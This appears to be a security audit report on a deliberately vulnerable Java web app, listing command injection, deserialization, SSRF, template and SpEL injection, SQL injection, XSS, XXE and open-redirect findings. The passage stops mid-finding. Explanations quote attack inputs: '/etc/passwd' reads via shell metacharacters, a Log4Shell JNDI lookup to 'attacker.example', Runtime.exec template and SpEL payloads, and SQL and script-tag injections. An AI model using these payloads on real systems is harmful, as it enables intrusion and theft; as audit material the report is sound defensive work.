
## src/main/java/org/joychou/RMI/Server.java



### HIGH Unauthenticated RMI service and registry exposure
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application exports an RMI object and creates an RMI registry on port 1099 without any authentication, authorization, or network restriction. Any host that can reach the server can invoke the exported RMI object and use registry operations such as `bind`, `rebind`, `unbind`, and `list`. This allows an attacker to replace or remove the `"Hello"` binding, disrupt the service, redirect clients to a malicious RMI endpoint, or exploit the RMI protocol’s Java deserialization path to achieve remote code execution if a suitable deserialization gadget is available in the server runtime.

## src/main/java/org/joychou/controller/CommandInject.java



### CRITICAL OS command injection via filepath parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` query parameter is concatenated directly into a shell command executed by `sh -c`. An attacker can supply a value such as `/tmp;cat /etc/passwd` or `$(id)` to break out of the intended `ls` command and execute arbitrary shell commands, resulting in remote code execution on the server.

### CRITICAL OS command injection via Host header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header is concatenated directly into a shell command executed by `sh -c`. A malicious header such as `Host: localhost;cat /etc/passwd` or `Host: localhost|id` allows shell metacharacter injection, enabling arbitrary command execution and full compromise of the application server.

## src/main/java/org/joychou/controller/Cors.java



### HIGH Insecure CORS origin reflection with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects any `Origin` header value in `Access-Control-Allow-Origin` and sets `Access-Control-Allow-Credentials: true`. An attacker can host a page at an arbitrary origin, issue a cross-origin request to `/cors/vuln/origin` with credentials included, and have the browser send the victim's cookies while allowing the attacker's JavaScript to read the response. This enables cross-origin authenticated data theft or session-based information disclosure.

### LOW Wildcard CORS on data endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint allows any origin to read its response. Although credentials are not explicitly permitted, any malicious website can fetch `/cors/vuln/setHeader` and read the returned data, which includes PII-like information. This weakens the same-origin policy and should be restricted to trusted origins or removed if the data is sensitive.

## src/main/java/org/joychou/controller/Deserialize.java



### [CRITICAL] Insecure Java object deserialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: An attacker can set the rememberMe cookie to a Base64-encoded malicious serialized object, such as a Commons-Collections gadget. The endpoint deserializes it with an unfiltered ObjectInputStream, allowing arbitrary code execution on the server.

### [MEDIUM] Blacklist-based Java object deserialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:77`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
in.close();
```
- **Explanation**: This endpoint still deserializes untrusted cookie data and relies on a blacklist in AntObjectInputStream. Blacklist filters are bypassable with unlisted or newly discovered gadget classes, so it is an insufficient deserialization control. A strict allowlist or ObjectInputFilter is required.

### [CRITICAL] Insecure Jackson polymorphic deserialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:93`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The payload request parameter is attacker-controlled and is deserialized with Jackson default typing enabled. This allows the JSON to specify arbitrary Java classes, enabling instantiation of dangerous classes (for example, a JNDI realm factory) and leading to JNDI injection, SSRF, or remote code execution.

## src/main/java/org/joychou/controller/Fastjson.java



### [CRITICAL] Insecure Fastjson deserialization of untrusted input
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The `POST /fastjson/deserialize` endpoint passes the raw attacker-controlled request body directly to Fastjson `JSON.parseObject`. Fastjson can process `@type` fields and instantiate arbitrary classes when autoType is enabled or the library version is vulnerable. Because no safeMode, allowlist, or input validation is applied, an unauthenticated attacker can submit a JSON payload containing a gadget class (for example `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) to achieve remote code execution.

### [HIGH] Hardcoded malicious Fastjson payload with dangerous autoType parsing
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:33`
- **CWE**: CWE-502
- **Evidence**:
```
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The `main` method contains a hardcoded Fastjson autoType payload with base64-encoded malicious bytecode and parses it with `Feature.SupportNonPublicField`. If this method is executed (for example from an IDE, test harness, CI job, or manual invocation), Fastjson will instantiate the embedded `TemplatesImpl` class and run arbitrary code; the payload attempts to execute `open -a Calculator`. This is a concrete dangerous code path and should be removed.

## src/main/java/org/joychou/controller/FileUpload.java



## src/main/java/org/joychou/controller/Jwt.java



### [MEDIUM] Sensitive authentication cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:44`
- **CWE**: CWE-614
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT is stored in a cookie that is marked `Secure` but not `HttpOnly`. If an attacker achieves XSS or another client-side injection, they can read `document.cookie`, steal the `USER_COOKIE` JWT, and use it to impersonate the user on any endpoint that trusts this cookie. Setting `cookie.setHttpOnly(true)` would prevent JavaScript access.

## src/main/java/org/joychou/controller/Log4j.java



### CRITICAL Log4j JNDI lookup injection (Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The endpoint accepts an untrusted `token` parameter and passes it directly to `logger.error(token)`. If the application uses a vulnerable Log4j version, an attacker can supply a payload such as `${jndi:ldap://attacker.example:1389/exploit}` in the `token` query parameter. This triggers Log4j message lookup, causing the server to perform an outbound JNDI/LDAP/RMI request to the attacker-controlled endpoint and potentially achieve remote code execution.

## src/main/java/org/joychou/controller/PathTraversal.java



### [HIGH] Path traversal allowing arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}

private String getImgBase64(String imgFile) throws IOException {

    logger.info("Working directory: " + System.getProperty("user.dir"));
    logger.info("File path: " + imgFile);

    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    } else {
        return "File doesn't exist or is not a file.";
    }
}
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(...)` and `Files.readAllBytes(...)` without validation, canonicalization, or restriction to an intended directory. An attacker can supply traversal sequences such as `../../../../../etc/passwd` to read arbitrary files accessible to the application process. The file contents are returned Base64-encoded, enabling disclosure of sensitive data such as credentials, configuration files, private keys, or source code.

## src/main/java/org/joychou/controller/QLExpress.java



### CRITICAL QLExpress expression injection allowing remote code execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/qlexpress/vuln1` endpoint passes the raw HTTP request body directly to `ExpressRunner.execute` without any sandboxing, method whitelist, or `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods`. An unauthenticated attacker can submit a malicious QLExpress script, such as the payload in the comment that creates a `URLClassLoader` and instantiates a remote class, or invoke `Runtime.getRuntime().exec(...)`, resulting in arbitrary Java code execution on the server and full compromise.

## src/main/java/org/joychou/controller/Rce.java



### CRITICAL OS command injection in CommandExec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    StringBuilder sb = new StringBuilder();

    try {
        Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec`, allowing an unauthenticated attacker to execute arbitrary OS commands via `/rce/runtime/exec?cmd=...`, resulting in full remote code execution on the server.

### CRITICAL Shell command injection in processBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `cmd` request parameter is passed to `/bin/sh -c`, allowing an attacker to inject and execute arbitrary shell commands via `/rce/ProcessBuilder?cmd=...`, resulting in full remote code execution on the server.

### CRITICAL JavaScript code injection via Nashorn engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is used to load and evaluate remote JavaScript code. An attacker can supply a malicious URL containing JavaScript that can access Java APIs through the script engine, resulting in remote code execution and potentially server-side request forgery.

### CRITICAL Unsafe YAML deserialization in yarm
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: The `content` request parameter is deserialized with SnakeYAML using the default constructor, which allows arbitrary Java object instantiation from untrusted YAML. An attacker can send a malicious YAML payload to achieve remote code execution.

### CRITICAL Groovy code injection in groovyshell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated directly as Groovy code. An attacker can supply arbitrary Groovy/Java expressions via `/rce/groovy?content=...`, resulting in full remote code execution on the server.

## src/main/java/org/joychou/controller/SQLI.java



### [CRITICAL] SQL Injection in JDBC query built from user input
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
              Statement statement = con.createStatement();
              String sql = "select * from users where username = '" + username + "'";
              logger.info(sql);
              ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into a SQL string and executed with a `Statement`. An attacker can supply values such as `' OR '1'='1` or `UNION SELECT ...` to alter query logic, bypass authentication, read arbitrary database data, or perform other database operations depending on the database user’s privileges.

### [CRITICAL] SQL Injection via misused PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
              String sql = "select * from users where username = '" + username + "'";
              PreparedStatement st = con.prepareStatement(sql);

              logger.info(st.toString());
              ResultSet rs = st.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the user-controlled `username` value is concatenated into the SQL string before the statement is prepared. This defeats parameterization and leaves the query injectable in the same way as the plain `Statement` version.

### [CRITICAL] SQL Injection in MyBatis username lookup
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
      /**
       * <p>Sql injection of mybatis vuln code.</p><br>
       * <a href="http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1</a>
       * <p>select * from users where username = 'joychou' or '1'='1' </p>
       */
      @GetMapping("/mybatis/vuln01")
      public List<User> mybatisVuln01(@RequestParam("username") String username) {
          return userMapper.findByUserNameVuln01(username);
      }
```
- **Explanation**: The controller forwards the untrusted `username` parameter to a MyBatis mapper method that is documented as vulnerable to SQL injection. An attacker can use payloads such as `joychou' or '1'='1` to change the query semantics and retrieve all rows or other sensitive data.

### [CRITICAL] SQL Injection in MyBatis LIKE lookup
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
      /**
       * <p>Sql injection of mybatis vuln code.</p><br>
       * <a href="http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1</a>
       * <p>select * from users where username like '%joychou' or '1'='1%' </p>
       */
      @GetMapping("/mybatis/vuln02")
      public List<User> mybatisVuln02(@RequestParam("username") String username) {
          return userMapper.findByUserNameVuln02(username);
      }
```
- **Explanation**: The untrusted `username` parameter is passed to a MyBatis mapper method documented as vulnerable in a `LIKE` query. An attacker can inject SQL through the `username` value, for example with `joychou' or '1'='1`, to bypass the intended filter and retrieve unauthorized data.

### [CRITICAL] SQL Injection in MyBatis ORDER BY clause
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
      /**
       * <p>Sql injection of mybatis vuln code.</p><br>
       * <a href="http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--">http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--</a>
       * <p> select * from users order by id desc-- asc</p>
       */
      @GetMapping("/mybatis/orderby/vuln03")
      public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
          return userMapper.findByUserNameVuln03(sort);
      }
```
- **Explanation**: The untrusted `sort` parameter is passed directly to a MyBatis mapper method documented as vulnerable in an `ORDER BY` clause. An attacker can inject SQL through the `sort` value, for example `id desc--`, to manipulate query behavior and potentially perform blind or error-based SQL injection.

### [HIGH] Sensitive user password exposure in HTTP response and logs
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```
              while (rs.next()) {
                  String res_name = rs.getString("username");
                  String res_pwd = rs.getString("password");
                  String info = String.format("%s: %s\n", res_name, res_pwd);
                  result.append(info);
                  logger.info(info);
              }
```
- **Explanation**: The endpoint returns the `password` column for matched users in the HTTP response and also logs it. Similar code exists in the other JDBC endpoints. Anyone who can reach these endpoints can obtain credential material for any username, enabling account takeover, credential stuffing, or further internal attacks.

## src/main/java/org/joychou/controller/SSRF.java



### HIGH SSRF via URLConnectionVuln endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection` without protocol or host validation. The surrounding comment states that `URLConnection` supports `file`, `ftp`, `mailto`, `http`, `https`, `jar`, and `netdoc`, and that redirects are followed by default. An attacker can use this endpoint to request internal services, cloud metadata endpoints, or local files such as `file:///etc/passwd`, leading to information disclosure or internal network access.

### HIGH SSRF via HttpURLConnectionVuln endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The `url` parameter is used to build an HTTP request without SSRF protection. The comment indicates that redirects are followed by default. An attacker can point the request at internal hosts, internal APIs, or cloud metadata services, enabling network reconnaissance, credential theft, or access to internal resources.

### HIGH SSRF and local file disclosure via openStream endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    InputStream inputStream = null;
    OutputStream outputStream = null;
    try {
        String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
        // download
        response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
  
        URL u = new URL(url);
        int length;
        byte[] bytes = new byte[1024];
        inputStream = u.openStream(); // send request
```
- **Explanation**: The endpoint accepts a user-controlled URL and calls `new URL(url).openStream()` without validating the protocol or target host. Because `java.net.URL` supports the `file` protocol, an attacker can request `file:///etc/passwd` or other sensitive local files and have the contents streamed back to the client. The same endpoint can also be used to make requests to internal network services.

### HIGH SSRF via HttpSyncClients endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpAsyncClients` without SSRF validation. An attacker can supply internal URLs to access internal services, perform network scanning, or retrieve sensitive data from intranet hosts or cloud metadata endpoints.

### HIGH SSRF via RestTemplateUrlBanRedirects endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: The `url` parameter is passed to `httpService.RequestHttpBanRedirects` without SSRF protection. Even if redirects are disabled, the initial request can still target internal hosts, internal APIs, or cloud metadata services, allowing an attacker to read or interact with internal resources.

### HIGH SSRF via RestTemplateUrl endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The `url` parameter is passed to `httpService.RequestHttp` without SSRF validation. The endpoint allows an attacker to make server-side requests to arbitrary internal or external hosts, enabling internal network access, service discovery, or retrieval of sensitive data.

### HIGH SSRF via hutoolHttp endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The `url` parameter is passed directly to Hutool’s `HttpUtil.get` without SSRF protection. An attacker can request internal services, cloud metadata endpoints, or other restricted network resources, resulting in information disclosure or internal network access.

### HIGH DNS-rebinding SSRF via DnsRebind endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint performs an SSRF check on the URL and then makes a separate HTTP request to the same URL. It also sets `networkaddress.cache.negative.ttl` to `0`, which weakens DNS negative caching and facilitates DNS-rebinding attacks. An attacker can cause the hostname to resolve to a safe IP during validation and then resolve to an internal IP when `HttpUtil.get(url)` is executed, bypassing the SSRF check and accessing internal resources.

## src/main/java/org/joychou/controller/SSTI.java



### CRITICAL Server-Side Template Injection in Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate`, which interprets it as a Velocity template. An attacker can send a malicious template such as `#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")` to invoke arbitrary Java methods, including `Runtime.exec`, achieving remote code execution and full server compromise.

## src/main/java/org/joychou/controller/SpEL.java



### [CRITICAL] SpEL injection leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: An attacker can supply a malicious SpEL expression through the `value` request parameter, for example `T(java.lang.Runtime).getRuntime().exec('open -a Calculator')`. The endpoint parses and evaluates the user-controlled expression with no restrictive evaluation context, allowing arbitrary Java method invocation and remote code execution on the server.

### [CRITICAL] SpEL injection via StandardEvaluationContext leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```java
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: An attacker can supply a malicious SpEL template through the `value` request parameter, for example `#{T(java.lang.Runtime).getRuntime().exec('open -a Calculator')}`. The endpoint evaluates the user-controlled expression using `StandardEvaluationContext`, which permits type references and arbitrary method execution, enabling remote code execution on the server.

## src/main/java/org/joychou/controller/URLRedirect.java



### MEDIUM Open redirect via unvalidated URL parameter
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
return "redirect:" + url;
```
- **Explanation**: An attacker can request `/urlRedirect/redirect?url=https://evil.example` and cause the application to issue a redirect to an attacker-controlled site. This enables phishing, credential or token theft, and may bypass browser or application protections that trust the legitimate application domain.

### MEDIUM Open redirect via unvalidated Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is written directly into the `Location` header. An attacker can supply an external URL such as `https://evil.example` to force a 301 redirect to that site. Because the response is a permanent redirect, browsers or proxies may cache it, increasing the impact of the open redirect.

### MEDIUM Open redirect via unvalidated sendRedirect target
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The user-controlled `url` value is passed directly to `sendRedirect()`. An attacker can provide an external URL such as `https://evil.example` and cause the browser to be redirected to the attacker-controlled site, enabling phishing, credential theft, or abuse of trust in the application’s domain.

### MEDIUM Unvalidated internal forward to arbitrary path
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-285
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
```
- **Explanation**: The `url` parameter is used directly as a server-side forward path. An attacker can supply internal paths such as `/admin`, `/WEB-INF/sensitive.jsp`, or other restricted servlet/JSP resources and cause the server to forward the request to them. This can expose internal resources or bypass authorization controls that rely on the original request path, leading to information disclosure or access-control bypass.

## src/main/java/org/joychou/controller/XSS.java



### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly without HTML encoding or output sanitization. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` and persuade a victim to open it. If the response is rendered as HTML in the browser, the injected script executes in the victim’s origin, allowing session theft, credential capture, defacement, or further client-side attacks.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `/xss/stored/store` endpoint stores an unvalidated, unescaped user-supplied value in a cookie, and the `/xss/stored/show` endpoint returns that cookie value directly without encoding. An attacker can induce a victim to visit a malicious URL such as `/xss/stored/store?xss=<script>alert(1)</script>`, causing the victim’s browser to set the malicious cookie. When the victim later visits `/xss/stored/show`, the malicious script is reflected and executed in the victim’s browser, leading to the same impacts as reflected XSS.

## src/main/java/org/joychou/controller/XStreamRce.java



### CRITICAL Insecure deserialization via XStream
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:29`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint accepts user-controlled XML from the HTTP request body and deserializes it with XStream while explicitly allowing arbitrary type deserialization via `AnyTypePermission.ANY`. An attacker can send a crafted XML payload to `/xstream` that causes XStream to instantiate arbitrary classes and invoke dangerous methods, leading to remote code execution on the server.

## src/main/java/org/joychou/controller/XXE.java



### [HIGH] XXE via XMLReaderFactory.createXMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
              xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: An attacker who can reach `/xxe/xmlReader/vuln` can submit an XML body containing a `DOCTYPE` with external general or parameter entities. The `XMLReader` is created without disabling `disallow-doctype-decl` or external entity resolution, so the parser can be abused for local file disclosure, SSRF, or denial of service through entity expansion.

### [HIGH] XXE via JDOM2 SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
              // org.jdom2.Document document
              builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `/xxe/SAXBuilder/vuln` endpoint parses untrusted XML with a `SAXBuilder` that has no external-entity restrictions configured. A crafted XML payload can trigger external entity resolution, allowing file read, SSRF, or DoS.

### [HIGH] XXE via dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
              // org.dom4j.Document document
              reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `/xxe/SAXReader/vuln` endpoint parses untrusted XML with dom4j `SAXReader` without disabling external entities or DOCTYPE declarations. An attacker can supply an XXE payload to read local files, perform SSRF, or cause entity-expansion DoS.

### [HIGH] XXE via SAXParserFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
              SAXParser parser = spf.newSAXParser();
              parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `/xxe/SAXParser/vuln` endpoint creates a `SAXParserFactory` without setting secure XML features. Parsing user-controlled XML allows external entity resolution, enabling file disclosure, SSRF, or DoS.

### [HIGH] XXE via Apache Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
              digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The `/xxe/Digester/vuln` endpoint parses untrusted XML with `Digester` without disabling external entities or DOCTYPE declarations. A malicious XML document can cause external entity resolution, leading to file read, SSRF, or DoS.

### [HIGH] XXE via DocumentBuilderFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
              DocumentBuilder db = dbf.newDocumentBuilder();
              InputSource is = new InputSource(request.getInputStream());
              Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `/xxe/DocumentBuilder/vuln` endpoint parses the raw request body as XML without any XXE mitigations. Because the parsed node text is returned in the response, an attacker can use an external entity to directly disclose local file contents, and can also use remote entities for SSRF or entity expansion for DoS.

### [HIGH] XXE/XInclude via DocumentBuilderFactory with XIncludeAware
- **File**: `src/main/java/org/joychou/controller/XXE.java:298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
              dbf.setXIncludeAware(true);   // 支持XInclude
              dbf.setNamespaceAware(true);  // 支持XInclude
              DocumentBuilder db = dbf.newDocumentBuilder();
              StringReader sr = new StringReader(body);
              InputSource is = new InputSource(sr);
              Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `/xxe/DocumentBuilder/xinclude/vuln` endpoint enables XInclude on untrusted XML and does not disable DOCTYPE or external entities. An attacker can use either classic XXE or `xi:include` to read local files, trigger SSRF, or cause DoS. Included content is also written to the application log.

### [MEDIUM] XInclude processing of untrusted XML in purported secure endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:328`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
